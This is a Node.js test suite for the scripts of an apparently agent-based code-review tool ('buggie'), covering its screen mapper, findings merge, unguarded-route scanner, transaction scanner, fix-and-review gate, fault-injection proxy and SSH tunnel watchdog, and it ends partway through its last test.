// Tests for the scripts a run depends on. Run: node --test ~/.claude/buggie/evals/tests/*.test.mjs
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawn, spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, utimesSync, writeFileSync, existsSync, cpSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { mask } from '../../scripts/usage.mjs';

const HERE = dirname(fileURLToPath(import.meta.url)), S = join(HERE, '..', '..', 'scripts'), made = [];
after(() => { for (const d of made) rmSync(d, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }); });
// The folder name holds a space on purpose: unquoted paths broke a run.
const dir = (files = {}) => { const d = mkdtempSync(join(tmpdir(), 'buggie test ')); made.push(d); for (const [f, t] of Object.entries(files)) { mkdirSync(dirname(join(d, f)), { recursive: true }); writeFileSync(join(d, f), typeof t === 'string' ? t : JSON.stringify(t)); } return d; };
const run = (script, ...args) => { const r = spawnSync(process.execPath, [join(S, script), ...args], { encoding: 'utf8' }); return { code: r.status, out: r.stdout + r.stderr, json: () => JSON.parse(r.stdout) }; };
const PNG = 'x'.repeat(600);
// A free port from the system: a random one can meet another test's app that is still running.
const freePort = () => new Promise((r) => { const s = createServer().listen(0, '127.0.0.1', () => { const { port } = s.address(); s.close(() => r(port)); }); });

const NEXT_APP = {
  'src/app/layout.tsx': 'import { Nav } from "@/components/Nav"; export default function Layout({ children }) { return <body><Nav/>{children}</body>; }',
  'src/components/Nav.tsx': 'export function Nav() { return <nav><a href="/">Home</a></nav>; }',
  'src/app/page.tsx': 'export default function HomePage() { return <h1>Home</h1>; }',
  'src/app/courses/[id]/page.tsx': 'import { CourseView } from "@/components/CourseView"; export default function CoursePage() { return <CourseView/>; }',
  'src/components/CourseView.tsx': 'import { Rules } from "./Rules"; type View = "modules" | "concepts";\nexport function CourseView() { const tabs = [{ key: "modules", label: "Modules" }, { key: "concepts" as const, label: `Concepts (${n})` }]; return <div role="tablist">{view === "modules" && <p/>}{view === "concepts" && <Rules/>}</div>; }',
  'src/components/Rules.tsx': 'export function Rules() { return <><button>Rules</button><ArchiveRulesDialog/></>; }\nfunction ArchiveRulesDialog() { return <dialog aria-label="Archive rules"><form/></dialog>; }',
  'src/components/Orphan.tsx': 'export function Orphan() { return <div role="dialog" aria-label="Old wizard"></div>; }',
  'src/app/api/ask/route.ts': 'export async function POST() {}', 'worker/worker.mjs': 'export const x = 1;',
};

test('feature-map: finds a tab with a live count in its name, a dialog three levels down, and screens nothing leads to', () => {
  const d = dir(NEXT_APP); const m = run('feature-map.mjs', d, '--json').json(); const all = m.features.flatMap((f) => f.screens.map((s) => ({ ...s, feature: f.name })));
  const has = (n, f) => all.find((s) => s.name === n && s.feature === f); assert.ok(has('Concepts', 'Courses'), 'Concepts tab'); assert.ok(has('Archive rules', 'Courses'), 'dialog below it'); assert.match(has('Archive rules', 'Courses').how, /CourseView > Rules/);
  assert.ok(has('Old wizard', 'Screens no route leads to')); assert.match(all.find((s) => s.main && s.feature === 'Courses').needs, /largest real course/); assert.ok(m.features.some((f) => f.name === 'Background work')); assert.deepEqual(m.looseApi, ['ask']);
});

test('feature-map: check fails until every sub-screen has a real picture, for each audience, with the largest record', () => {
  const d = dir({ ...NEXT_APP, '.buggierc.json': { audiences: { owner: ['/courses/**', '/'], visitor: ['/courses/**'] } } }); const m = run('feature-map.mjs', d, '--json').json(); const f = m.features.find((x) => x.name === 'Courses'); const r = join(d, '.buggie', 'run-1');
  mkdirSync(join(r, 'screens'), { recursive: true }); const main = f.screens.find((s) => s.main); const rows = [];
  const put = (list) => writeFileSync(join(r, 'screens', 'screens.json'), JSON.stringify({ rows: list }));
  put(f.screens.map((s) => ({ id: s.id, audience: 'owner', width: 1280, shot: 'gone.png' }))); assert.match(run('feature-map.mjs', d, 'check', f.id, '--run', r).out, /never opened/, 'a picture that is not on disk is not evidence');
  writeFileSync(join(r, 'screens', 'a.png'), PNG); for (const s of f.screens) for (const w of [1280, 375]) rows.push({ id: s.id, audience: 'owner', width: w, shot: 'a.png', record: 'default' });
  put(rows); let c = run('feature-map.mjs', d, 'check', f.id, '--run', r); assert.equal(c.code, 1); assert.match(c.out, /not judged as visitor on a phone/); assert.match(c.out, /not opened with the largest real course/); assert.equal(run('feature-map.mjs', d, 'done', f.id, '--run', r).code, 1);
  for (const w of [1280, 375]) rows.push({ id: main.id, audience: 'visitor', width: w, shot: 'a.png', record: 'largest: 11 modules' }); put(rows); c = run('feature-map.mjs', d, 'done', f.id, '--run', r); assert.equal(c.code, 0, c.out);
  assert.match(run('feature-map.mjs', d, 'next').out, /Home/); writeFileSync(join(d, 'src/components/Rules.tsx'), NEXT_APP['src/components/Rules.tsx'] + '\nexport const N = () => <NewThingModal/>;'); const again = run('feature-map.mjs', d, '--json').json().features.find((x) => x.name === 'Courses'); assert.equal(again.status, 'todo', 'a new sub-screen reopens a finished feature'); assert.equal(again.screens.find((s) => s.main).id, main.id, 'ids stay');
});

test('feature-map: a hand-written server page that shows records needs its largest one; "/**" covers "/"; a rename keeps the id', () => {
  const d = dir({ 'server.mjs': "if (url.pathname === '/') return send(page('index.html'));\nif (/^\\/course\\/\\d+$/.test(url.pathname)) return send(page('course.html'));\nif (url.pathname === '/api/courses') return x;", 'public/index.html': '<title>Home</title>', 'public/course.html': '<title>Course</title>', '.buggierc.json': { audiences: { staff: ['/**'] } } }); const one = run('feature-map.mjs', d, '--json').json(); const c = one.features.find((f) => f.name === 'Course');
  assert.deepEqual(c.routes, ['/course/:id']); assert.match(c.screens[0].needs, /largest real course/); assert.deepEqual(one.features.flatMap((f) => f.screens.map((s) => s.audiences[0])), ['staff', 'staff']); assert.deepEqual(one.looseApi, []);
  writeFileSync(join(d, '.buggierc.json'), JSON.stringify({ features: { Training: ['/course/**', '/api/courses'] } })); assert.equal(run('feature-map.mjs', d, '--json').json().features.find((f) => f.name === 'Training').id, c.id);
});

test('findings-merge: a cause path is read from the app folder, saved with the findings, and refused when missing', () => {
  const f = (n) => ({ type: 'BUG', severity: 'HIGH', confidence: 'CONFIRMED', category: 'security', file: `api/${n}.js`, anchor: n, claim: `${n} has no owner check` }); const d = dir({ '.buggie/run-1/agents/S1.json': [f('tasks'), f('notes')], '.buggie/run-1/agents/x.json': [{ of: 'T1', mistake: 'not a finding' }] }); const go = (...a) => run('findings-merge.mjs', d, '--in', join(d, '.buggie/run-1/agents'), ...a); const all = go('--dry', '--json').json(); assert.equal(all.summary.total, 2);
  writeFileSync(join(d, '.buggie/root-causes.json'), JSON.stringify([{ id: 'C1', title: 'x', mechanism: 'no shared check', members: all.actionable.map((x) => x.fingerprint) }])); go('--causes', '.buggie/root-causes.json'); assert.deepEqual(JSON.parse(readFileSync(join(d, '.buggie/findings-latest.json'), 'utf8')).map((x) => x.root_cause), ['C1', 'C1']); assert.equal(go('--causes', 'nope.json').code, 2);
});

test('feature-map: a row added by hand survives a rescan, a waiver needs a reason, and a mockup must cover every row', () => {
  const d = dir(NEXT_APP); const f = run('feature-map.mjs', d, '--json').json().features.find((x) => x.name === 'Courses'); assert.equal(run('feature-map.mjs', d, 'add', f.id, '--name', 'Share box', '--kind', 'dialog').code, 0); assert.equal(run('feature-map.mjs', d, 'na', f.screens[1].id, '--why', 'no').code, 2);
  const after2 = run('feature-map.mjs', d, '--json').json().features.find((x) => x.id === f.id); assert.ok(after2.screens.some((s) => s.name === 'Share box')); const mock = join(d, 'mock.html'); writeFileSync(mock, after2.screens.slice(1).map((s) => `<div data-screen="${s.id}"></div>`).join('')); let r = run('feature-map.mjs', d, 'mock', f.id, mock); assert.equal(r.code, 1); assert.match(r.out, new RegExp(`MISSING  ${after2.screens[0].id}`));
  writeFileSync(mock, after2.screens.map((s) => `<div data-screen="${s.id}"></div>`).join('')); r = run('feature-map.mjs', d, 'mock', f.id, mock); assert.equal(r.code, 0);
});

test('scanners skip copies of the repo and know the project\'s own guard', () => {
  const route = 'import { ownerOnly } from "@/lib/guard"; export async function POST(req) { const who = await ownerOnly(req, true); return Response.json({}); }'; const files = { 'src/app/api/f/route.ts': 'export async function POST(req) { /* ownerOnly(req) later */ return Response.json({}); }' }; for (const n of ['a', 'b', 'c', 'e']) { files[`src/app/api/${n}/route.ts`] = route; files[`.claude/worktrees/w1/src/app/api/${n}/route.ts`] = route; files[`copies/w2/src/app/api/${n}/route.ts`] = route; } files['copies/w2/.git'] = 'gitdir: /x/.git/worktrees/w2';
  const d = dir(files); const j = run('sec-scan.mjs', d, '--json').json(); assert.equal(j.apiRoutesScanned, 5, 'worktrees are not counted'); assert.deepEqual(j.likelyGuards, [{ name: 'ownerOnly', routes: 4 }]); writeFileSync(join(d, '.buggierc.json'), JSON.stringify({ guards: ['ownerOnly'] }));
  assert.deepEqual(run('sec-scan.mjs', d, '--json').json().findings.filter((f) => f.id === 'unauth-route').map((f) => f.evidence), ['src/app/api/f/route.ts'], 'a guard in a comment guards nothing');
});

test('baseline-green makes generated types before the typecheck', () => {
  const d = dir({ 'package.json': { name: 'x', scripts: { typegen: 'node -e "require(\'fs\').writeFileSync(\'types.ok\',\'\')"', typecheck: 'node -e "process.exit(require(\'fs\').existsSync(\'types.ok\')?0:1)"' } } }); const r = run('baseline-green.mjs', d, '--json'); assert.equal(r.code, 0, r.out);
  const b = dir({ 'package.json': { name: 'y', scripts: { build: 'node -e "require(\'fs\').writeFileSync(\'types.ok\',\'\')"', typecheck: 'node -e "process.exit(require(\'fs\').existsSync(\'types.ok\')?0:1)"' } } }); assert.equal(run('baseline-green.mjs', b, '--build', '--json').code, 0, 'the build comes first');
});

test('tx-scan: finds the second connection, directly and through helpers, and stays quiet about the rest', () => {
  const d = dir({ 'lib/a.ts': `import { audit, name } from "./b";
export const bad1 = () => sql.begin(async (tx) => { await tx\`update a set b = 1\`; await sql\`insert into log values (1)\`; });
export const bad2 = () => sql.begin(async (tx) => { await tx\`x\`; await audit("saved"); });
export const bad3 = () => sql.begin(async (tx) => { await fetch("https://x.test"); });
export const good = () => sql.begin(async (tx) => { const db = tx as unknown as typeof sql; /* await sql\`no\` */ await audit("ok", db); await tx\`select 'await sql'\`; const n = name(1); });`,
    'lib/b.ts': 'export async function audit(t: string, db = sql) { await write(t); }\nasync function write(t: string) { await sql`insert into audit values (${t})`; }\nexport function name(n: number) { return String(n); }' });
  const j = run('tx-scan.mjs', d, '--json').json(); assert.equal(j.transactions, 4); assert.deepEqual(j.found.map((f) => [f.line, f.hits.map((h) => h.kind).join()]), [[2, 'client'], [3, 'helper'], [4, 'outside']]);
});

test('fix-gate: a lost handover, an unreviewed diff and a change after the review each keep the round open', () => {
  const d = dir({ 'a.js': 'export const a = 1;\n', 'schema.sql': 'create table t (id int);\n' }); const g = (...a) => execFileSync('git', ['-C', d, '-c', 'user.name=t', '-c', 'user.email=t@example.com', ...a], { stdio: 'pipe' }); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'x'); const r = join(d, '.buggie', 'run-1'); mkdirSync(join(r, 'fixes'), { recursive: true }); mkdirSync(join(r, 'review'));
  writeFileSync(join(d, 'a.js'), 'export const a = 2;\n'); writeFileSync(join(r, 'fixes', 'app.json'), JSON.stringify({ unit: 'app', fixer: 'FX1', files_touched: ['a.js'], handed_off: [{ to: 'schema', file: 'schema.sql', what: 'add the column', look_for: 'refunded_at timestamptz' }] }));
  const gate = (c) => run('fix-gate.mjs', c, d, '--run', r, '--base', 'HEAD'); assert.equal(gate('handoffs').code, 1); assert.match(gate('handoffs').out, /MISSING {2}app -> schema/); writeFileSync(join(d, 'schema.sql'), 'create table t (id int,\n  refunded_at   timestamptz);\n'); assert.equal(gate('handoffs').code, 0);
  const s = gate('split').out; assert.match(s, /nobody/); writeFileSync(join(r, 'fixes', 'schema.json'), JSON.stringify({ unit: 'schema', fixer: 'FX2', files_touched: ['schema.sql'] })); const ids = Object.fromEntries([...gate('split').out.matchAll(/(\w+)\s+diff (\w+)/g)].map((m) => [m[1], m[2]])); assert.match(gate('check').out, /nobody has reviewed/);
  const rev = (u, o) => writeFileSync(join(r, 'review', `${u}.r1.json`), JSON.stringify({ diff: ids[u], reviewer: 'RV1', findings: [], ...o })); rev('schema'); rev('app', { reviewer: 'FX1' }); assert.match(gate('check').out, /not be the fixer/); rev('app', { findings: [{ severity: 'HIGH', claim: 'freezes' }] }); assert.match(gate('check').out, /freezes/); rev('app'); assert.equal(gate('check').code, 0, gate('check').out);
  writeFileSync(join(d, 'a.js'), 'export const a = 3;\n'); assert.match(gate('check').out, /changed since/);
});

test('run-kit: the crew is counted from the roster, and only exact ids are offered for deletion', () => {
  const d = dir(); const r = run('run-kit.mjs', 'new', d).out.trim(); assert.ok(existsSync(join(r, 'BRIEF.md'))); writeFileSync(join(r, 'roster.json'), JSON.stringify({ crew: [1, 2, 3].map((n) => ({ label: 'S' + n, agent: 'flow-tracer', why: 'courses' })) })); assert.match(run('run-kit.mjs', 'crew', r).out, /Crew: {8}3 specialists/);
  writeFileSync(join(r, 'agents', 'S1.json'), JSON.stringify([{ type: 'COVERAGE', left_behind: [{ where: 'videos', id: 'abc' }] }])); writeFileSync(join(r, 'agents', 'S2.json'), JSON.stringify([{ type: 'COVERAGE', left_behind: [{ where: 'videos', id: 'buggie-test-%' }] }])); writeFileSync(join(r, 'agents', 'S3.json'), '[{"type":"COVERAGE"}]'); const l = run('run-kit.mjs', 'left', r); assert.equal(l.code, 1); assert.match(l.out, /videos: abc/); assert.match(l.out, /NOT AN EXACT ID/); assert.match(l.out, /Said nothing about clean-up: S3/);
});

test('collect: takes the last JSON in a transcript, broken escapes included', () => {
  const line = (text) => JSON.stringify({ type: 'assistant', message: { content: [{ type: 'text', text }] } }); const d = dir({ 'p/s/subagents/agent-a1.jsonl': [line('Starting [1/3]'), line('Here it is:\n[{"severity":"HIGH","claim":"uses \\` and C:\\dir"},{"type":"COVERAGE"}]')].join('\n'), 'p/s/subagents/agent-b2.jsonl': line('still going') }); const r = join(d, 'run'); mkdirSync(r);
  const c = run('collect.mjs', r, 'S1=a1', 'S2=b2', '--transcripts', d); assert.equal(c.code, 1); assert.match(c.out, /S1: 1 HIGH/); assert.match(c.out, /S2: not finished/); assert.equal(JSON.parse(readFileSync(join(r, 'agents', 'S1.json'), 'utf8')).length, 2);
});

test('fault-proxy: bad rules get a 400, the proxy lives on, and one agent cannot touch another\'s rules', async () => {
  const p = 4300 + Math.floor(Math.random() * 400), u = `http://127.0.0.1:${p}`; const c = spawn(process.execPath, [join(S, 'fault-proxy.mjs'), '--port', String(p)], { stdio: 'ignore' }); const post = (a, body) => fetch(`${u}/__rules?agent=${a}`, { method: 'POST', body });
  try { for (let i = 0; i < 50; i++) try { await fetch(`${u}/__stats`); break; } catch { await new Promise((r) => setTimeout(r, 100)); }
    assert.equal((await post('S1', JSON.stringify([{ match: 'mark-S1', status: 503, first: 1 }]))).status, 200); for (const bad of ['{oops', '{}', '[null]', '[{"status":500}]', '[{"match":"mark-S2","status":9999}]', '[{"match":"mark-S2","headers":{"a b":"x"}}]', '[{"match":"mark-S2","headers":{"a":"x\\ny"}}]']) assert.equal((await post('S2', bad)).status, 400, bad);
    assert.equal((await post('S2', '[{"match":"mark-S"}]')).status, 409); assert.equal((await fetch(`${u}/v1/x`, { method: 'POST', body: 'mark-S1' })).status, 503); assert.equal((await fetch(`${u}/v1/x`, { method: 'POST', body: 'mark-S1' })).status, 200); assert.equal((await fetch(`${u}/v1/x?q=%E0%A4%A`)).status, 200); assert.equal((await (await fetch(`${u}/__log?agent=S1`)).json()).length, 2); await fetch(`${u}/__rules?agent=S2`, { method: 'DELETE' }); assert.equal((await (await fetch(`${u}/__rules`)).json()).S1.length, 1);
  } finally { c.kill(); }
});

test('tunnel: replaces a connection that has gone silent, and stops only itself', async () => {
  const d = dir({ 'ssh.mjs': `import { createServer } from 'node:net'; import { connect } from 'node:net'; import { appendFileSync, readFileSync } from 'node:fs';
const [lp, , rp] = process.argv[process.argv.indexOf('-L') + 1].split(':'); const log = process.argv[2]; appendFileSync(log, 'x'); const first = readFileSync(log, 'utf8').length === 1; let silent = false; if (first) setTimeout(() => { silent = true; }, 1500);
createServer((c) => { c.on('error', () => {}); if (silent) return; const s = connect(Number(rp), '127.0.0.1'); s.on('error', () => {}); c.on('data', (d) => { if (!silent) s.write(d); }); s.on('data', (d) => { if (!silent) c.write(d); }); }).listen(Number(lp), '127.0.0.1');` });
  const web = createServer((q, r) => r.end('ok')).listen(0, '127.0.0.1'); await new Promise((r) => web.on('listening', r)); const lp = 4750 + Math.floor(Math.random() * 200), state = join(d, 'state.json'); const t = spawn(process.execPath, [join(S, 'tunnel.mjs'), 'start', '--ssh', 'nobody@example.com', '--ssh-command', `${process.execPath}|${join(d, 'ssh.mjs')}|${join(d, 'log')}`, '--map', `${lp}:127.0.0.1:${web.address().port}`, '--health', `http://127.0.0.1:${lp}/`, '--state', state, '--every', '300'], { stdio: 'ignore' });
  try { const end = Date.now() + 25000; let s = {}; while (Date.now() < end && !(s.restarts >= 1 && s.healthy)) { await new Promise((r) => setTimeout(r, 200)); try { s = JSON.parse(readFileSync(state, 'utf8')); } catch {} } assert.ok(s.restarts >= 1 && s.healthy, JSON.stringify(s)); assert.equal(await (await fetch(`http://127.0.0.1:${lp}/`)).text(), 'ok');
    const stop = run('tunnel.mjs', 'stop', '--state', state); assert.equal(stop.code, 0); await new Promise((r) => setTimeout(r, 500)); await assert.rejects(fetch(`http://127.0.0.1:${lp}/`)); assert.equal(existsSync(state), false);
  } finally { t.kill(); web.closeAllConnections(); web.close(); }
});

test('fix-gate: nothing to compare is a failure, never a pass', () => {
  const d = dir({ 'apps/web/a.js': '1\n', 'apps/web/caf\u00e9.js': '1\n', 'top.js': '1\n' }); const g = (...a) => execFileSync('git', ['-C', d, '-c', 'user.name=t', '-c', 'user.email=t@example.com', ...a], { encoding: 'utf8', stdio: 'pipe' }); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'x'); const base = g('rev-parse', 'HEAD').trim();
  const app = join(d, 'apps', 'web'), r = join(app, '.buggie', 'r'); mkdirSync(join(r, 'fixes'), { recursive: true }); mkdirSync(join(r, 'review')); const fix = (o) => writeFileSync(join(r, 'fixes', 'u1.json'), JSON.stringify(o)); const unit = { unit: 'u1', agent_id: 'fx9', files_touched: ['a.js', 'caf\u00e9.js'] }; fix(unit); const gate = (c, ...a) => run('fix-gate.mjs', c, app, '--run', r, ...a);
  assert.equal(gate('check').code, 2, '--base is required'); assert.equal(gate('check', '--base', base).code, 1, 'no change at all'); writeFileSync(join(app, 'a.js'), '2\n'); writeFileSync(join(app, 'caf\u00e9.js'), '2\n'); writeFileSync(join(app, 'new \u00e9.js'), '3\n'); fix({ ...unit, files_touched: [...unit.files_touched, 'new \u00e9.js'] });
  const id = () => gate('split', '--base', base).out.match(/diff (\w+)/)[1]; const first = id(); assert.match(readFileSync(join(r, 'review', 'u1.diff'), 'utf8'), /a\.js[\s\S]*NEW FILE/); const rev = (list, who = 'rv1') => writeFileSync(join(r, 'review', 'u1.r1.json'), JSON.stringify([...list, { type: 'COVERAGE', diff: first, agent_id: who }])); const check = () => gate('check', '--base', base);
  rev([]); assert.equal(check().code, 0, check().out); rev([], 'fx9'); assert.equal(check().code, 1, 'the fixer reviewing itself'); rev([{ severity: 'high', claim: 'boom' }]); assert.equal(check().code, 1); rev([{ claim: 'no severity' }]); assert.equal(check().code, 1); rev([{ severity: 'LOW', claim: 'nit' }]); assert.equal(check().code, 0); writeFileSync(join(app, 'a.js'), '4\n'); assert.match(check().out, /changed since/, 'a change in a subfolder app is seen'); assert.notEqual(id(), first);
  writeFileSync(join(app, 'a.js'), '2\n'); g('add', '-A', 'apps/web/a.js', 'apps/web/caf\u00e9.js', 'apps/web/new \u00e9.js'); g('commit', '-qm', 'fix'); assert.equal(check().code, 0, 'committing the reviewed files changes nothing');
  fix({ ...unit, handed_off: [{ to: 'x', file: 'typo.js', gone: 'secretKey123' }] }); assert.equal(gate('handoffs').code, 1); fix([{ ...unit, handed_off: [{ to: 'x', file: 'a.js', look_for: 'never_there' }] }]); assert.equal(gate('handoffs').code, 1); fix({ nonsense: 1 }); assert.equal(gate('handoffs').code, 2);
});

test('feature-map: routers it knows, comments it must not misread, pages with odd names, and an empty map', () => {
  const names = (files) => { const r = run('feature-map.mjs', dir(files), '--json'); return { code: r.code, f: r.json().features.map((f) => [f.name, f.screens.filter((s) => !s.na).map((s) => s.name)]) }; }; const page = (n) => `export default function ${n}() { return <h1>x</h1>; }`;
  const rr = Object.fromEntries(names({ 'src/App.tsx': 'import { Home } from "./Home"; import { Orders } from "./Orders"; import { Team } from "./Team"; export const App = () => <Routes><Route path="/" element={<Home/>}/><Route path="/orders" element={<Orders/>}/><Route path="/team" element={<Team/>}/></Routes>;', 'src/Home.tsx': 'export const Home = () => <p/>;', 'src/Team.tsx': 'export const Team = () => <p/>;', 'src/Orders.tsx': 'export const Orders = () => <RefundDialog/>;' }).f); assert.deepEqual(rr.Orders, ['Orders', 'Refund dialog']); assert.deepEqual(rr.Team, ['Team']);
  const rm = names({ 'app/root.tsx': page('Root'), 'app/routes/_index.tsx': page('Index'), 'app/routes/orders.$id.tsx': page('Order') }).f.map(([n]) => n); assert.ok(rm.includes('Home') && rm.includes('Orders'), rm.join());
  const up = names({ 'app/upload/page.tsx': 'export default function UploadPage() { return <><p>Don\'t wait</p><input accept="image/*"/><CropDialog/><DeleteModal/>{/* footer */}<ShareDrawer/></>; }', 'app/tests/page.tsx': page('TestsPage'), 'app/vendor/page.tsx': page('VendorPage') }).f; assert.deepEqual(Object.fromEntries(up).Upload, ['Upload', 'Crop dialog', 'Delete modal', 'Share drawer']); assert.ok(up.some(([n]) => n === 'Tests') && up.some(([n]) => n === 'Vendor'));
  const d = dir({ 'readme.txt': 'x' }); assert.equal(run('feature-map.mjs', d).code, 1); assert.equal(run('feature-map.mjs', d, 'next').code, 2);
});

test('feature-map: a layer needs its files read, and a removed screen\'s number is never used again', () => {
  const d = dir({ 'app/page.tsx': 'export default function HomePage() { return <><ADialog/><BDialog/></>; }', 'worker/worker.mjs': 'export const x = 1;' }); const scan = () => run('feature-map.mjs', d, '--json').json().features; const l = scan().find((f) => f.kind === 'layer'); assert.equal(run('feature-map.mjs', d, 'done', l.id, '--run', join(d, 'nope')).code, 2); const r = join(d, '.buggie', 'run-1', 'agents'); mkdirSync(r, { recursive: true }); assert.equal(run('feature-map.mjs', d, 'done', l.id, '--run', dirname(r)).code, 1); writeFileSync(join(r, 'R1.json'), JSON.stringify([{ type: 'COVERAGE', covered: ['worker/worker.mjs'] }])); assert.equal(run('feature-map.mjs', d, 'done', l.id, '--run', dirname(r)).code, 0);
  const home = () => scan().find((f) => f.name === 'Home').screens; const b = home().find((s) => s.name === 'Bdialog').id; writeFileSync(join(d, 'app/page.tsx'), 'export default function HomePage() { return <ADialog/>; }'); scan(); writeFileSync(join(d, 'app/page.tsx'), 'export default function HomePage() { return <><ADialog/><PayDialog/></>; }'); assert.notEqual(home().find((s) => s.name === 'Pay dialog').id, b);
});

test('findings-merge --feature keeps the other features\' findings; verdicts are applied and strays reported', () => {
  const f = (id, n) => ({ id, type: 'BUG', severity: 'HIGH', confidence: 'PROBABLE', category: 'logic', file: `${n}.js`, anchor: n, claim: `${n} loses the order` }); const d = dir({ '.buggie/r1/agents/S1.json': [f('S1-01', 'alpha'), f('S1-02', 'beta'), f('S1-03', 'gamma'), { type: 'COVERAGE' }], '.buggie/r1/skeptic/K1.json': [{ id: 'S1-01', verdict: 'UPHELD', severity_adjustment: 'lower' }, { id: 'S1-02', verdict: 'REFUTED', reason: 'guarded' }, { id: 'S1-03', verdict: 'UPHELD' }], '.buggie/r1/skeptic/K2.json': { id: 'S1-03', verdict: 'REFUTED', reason: 'other model' }, '.buggie/r2/agents/S1.json': [f('S1-01', 'delta'), { severity: 'CRITICAL', title: 'anyone can delete', file: 'x.js' }] }); const st = join(d, '.buggie');
  assert.equal(run('run-kit.mjs', 'verdicts', join(st, 'r1')).code, 0); const v = JSON.parse(readFileSync(join(st, 'r1', 'verified', 'S1.json'), 'utf8')); assert.deepEqual(v.map((x) => [x.id, x.confidence, x.severity]), [['S1-01', 'CONFIRMED', 'MEDIUM'], ['S1-03', 'UNVERIFIED', 'HIGH'], [undefined, undefined, undefined]]); writeFileSync(join(st, 'r1', 'skeptic', 'K3.json'), '[{"id":"nobody","verdict":"UPHELD"}]'); assert.equal(run('run-kit.mjs', 'verdicts', join(st, 'r1')).code, 1); writeFileSync(join(st, 'r1', 'skeptic', 'main.json'), '[{"id":"S1-03","verdict":"UPHELD","severity_adjustment":"lower"}]'); run('run-kit.mjs', 'verdicts', join(st, 'r1')); assert.equal(JSON.parse(readFileSync(join(st, 'r1', 'verified', 'S1.json'), 'utf8')).find((x) => x.id === 'S1-03').severity, 'MEDIUM');
  run('findings-merge.mjs', d, '--in', join(st, 'r1', 'verified'), '--feature', 'F01'); const two = run('findings-merge.mjs', d, '--in', join(st, 'r2', 'agents'), '--feature', 'F02', '--json').json(); assert.equal(two.summary.resolved, 0); assert.equal(two.summary.total, 2, 'a finding titled instead of claimed is kept'); assert.equal(JSON.parse(readFileSync(join(st, 'findings-latest.json'), 'utf8')).length, 4);
});

test('collect: a file written on the way is not the answer, and fixers stay out of the finders\' folder', () => {
  const msg = (...content) => JSON.stringify({ type: 'assistant', message: { content } }); const w = { type: 'tool_use', name: 'Write', input: { file_path: 'C:/t/plan.json', content: '[{"id":"F01"}]' } }; const d = dir({ 'agent-a1.jsonl': [msg(w), msg({ type: 'text', text: 'Still working.' })].join('\n'), 'agent-b1.jsonl': msg({ type: 'text', text: '{"unit":"u","files_touched":["a"]}' }), 'agent-c1.jsonl': msg({ type: 'text', text: '[{"type":"COVERAGE"}]' }) }); const r = join(d, 'run'); mkdirSync(r); const c = (...a) => run('collect.mjs', r, ...a, '--transcripts', d);
  assert.equal(c('S1=a1').code, 1); assert.equal(c('--to', 'fixes', 'u=b1').code, 0); assert.equal(existsSync(join(r, 'fixes', 'S1.json')), false); assert.equal(JSON.parse(readFileSync(join(r, 'fixes', 'u.json'), 'utf8')).agent_id, 'b1'); assert.equal(c('--to', 'review', 'u.r1=c1').code, 0); assert.equal(JSON.parse(readFileSync(join(r, 'review', 'u.r1.json'), 'utf8'))[0].agent_id, 'c1');
});

test('tx-scan: Drizzle and Prisma calls on the outer client are found', () => {
  const d = dir({ 'a.ts': 'export const a = () => db.transaction(async (tx) => { await db.query.users.findFirst({}); });\nexport const b = () => prisma.$transaction(async (tx) => { await prisma.$queryRaw`x`; await tx.order.create({}); });\nexport const c = () => prisma.$transaction(async (tx) => { await prisma.order.aggregate({}); });\nexport const ok = () => prisma.$transaction(async (tx) => { await tx.order.aggregate({}); });' }); assert.deepEqual(run('tx-scan.mjs', d, '--json').json().found.map((f) => [f.line, f.hits.length, f.hits[0].kind]), [[1, 1, 'client'], [2, 1, 'client'], [3, 1, 'client']]);
});

test('round two: shared packages, double ids, task checks, layer answers', () => {
  const d = dir({ 'apps/web/a.js': '1\n', 'packages/shared/p.js': '1\n' }); const g = (...a) => execFileSync('git', ['-C', d, '-c', 'user.name=t', '-c', 'user.email=t@example.com', ...a], { encoding: 'utf8', stdio: 'pipe' }); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'x'); const app = join(d, 'apps', 'web'), r = join(app, '.buggie', 'r'); for (const f of ['fixes', 'review', 'agents', 'skeptic']) mkdirSync(join(r, f), { recursive: true }); const gate = (c) => run('fix-gate.mjs', c, app, '--run', r, '--base', 'HEAD');
  writeFileSync(join(app, 'a.js'), '2\n'); writeFileSync(join(d, 'packages/shared/p.js'), 'shared change\n'); const fix = (list) => writeFileSync(join(r, 'fixes', 'u1.json'), JSON.stringify({ unit: 'u1', fixer: 'x', files_touched: list })); fix(['a.js']); assert.match(gate('split').out, /nobody/, 'a change outside the app is seen'); fix(['a.js', '../../packages/shared/p.js']); const id = gate('split').out.match(/u1 +diff (\w+) +2 files/)[1]; assert.match(readFileSync(join(r, 'review', 'u1.diff'), 'utf8'), /shared change/);
  writeFileSync(join(r, 'review', 'u1.r1.json'), JSON.stringify([{ type: 'TASK_CHECK', items: [] }, { type: 'COVERAGE', diff: id, agent_id: 'y' }])); assert.equal(gate('check').code, 0, gate('check').out);
  writeFileSync(join(r, 'agents', 'A.json'), '[{"id":"F1","severity":"high","claim":"x"}]'); writeFileSync(join(r, 'skeptic', 'K.json'), '[{"id":"F1","verdict":"UPHELD","severity_adjustment":"raise"}]'); run('run-kit.mjs', 'verdicts', r); assert.equal(JSON.parse(readFileSync(join(r, 'verified', 'A.json'), 'utf8'))[0].severity, 'CRITICAL'); writeFileSync(join(r, 'agents', 'B.json'), '[{"id":"F1","severity":"LOW","claim":"y"}]'); assert.equal(run('run-kit.mjs', 'verdicts', r).code, 2);
  const w = dir({ 'app/page.tsx': 'export default function HomePage() { return <p/>; }', 'jobs/worker.ts': 'export const a = 1;' }); const l = run('feature-map.mjs', w, '--json').json().features.find((f) => f.kind === 'layer'); const wr = join(w, '.buggie', 'run-1', 'agents'); mkdirSync(wr, { recursive: true }); for (const v of [[{ type: 'COVERAGE', covered: [join(w, 'jobs', 'worker.ts') + ' (read in full)'] }], { findings: [], coverage: { covered: ['jobs/worker.ts'] } }]) { writeFileSync(join(wr, 'R.json'), JSON.stringify(v)); assert.equal(run('feature-map.mjs', w, 'check', l.id, '--run', dirname(wr)).code, 0); }
